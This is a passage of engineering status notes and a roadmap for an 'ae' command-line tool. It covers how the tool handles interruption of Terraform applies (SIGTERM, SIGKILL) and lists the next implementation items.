sit under it.** A long-lived server can be stopped mid-apply in ways a one-shot CLI rarely is,
so the slice is as much §3.6.1 as §3.3.1: cancel and interrupt as separate signals, the
per-stack lane, isolated provider runs, the child record, and the stopping matrix. It is
verified against the real `ae` binary driving real Terraform through SIGTERM, a second SIGTERM
and SIGKILL mid-apply (`packages/cli/test/serve-terraform.test.mjs`), and each gate was broken
on purpose to check that a test fails.

Next: the published JSON Schema for `agentic/1` (the rest of item 2); `riskOf()` learning that
`ae infra ...` is the gated path, not an unknown command; then a `cockpit-svc` provider behind
the same `InfraProvider` seam, which needs a read-only plan verb in `cockpit-svc` first.

1. Ship `core/fold/codex.ts` + `node/codex/{adapter,owner}.ts` (`ordinal === 0`, dual-stream
   `call_id` dedupe, observational `lsof`/IPC probe).
2. ~~Add `ae serve --stdio` NDJSON child~~ (slice 2) + published JSON Schema for
   `"schema": "agentic/1"`.
3. Execute **Deletion Ledger M1** (Black Box `BashBlock.tsx` / `bash.ts` + `herdr-phone`
   `toolDetail`) and **M2** (Herdr `sheaf/commands-parse.mjs` + `commands-feed.mjs`).
4. Ship `node/herdr/{bind,attention,send}.ts` (time-ranged `Binding`, per-session append-only
   attention logs, CAS compare-and-send with content-hash receipt).
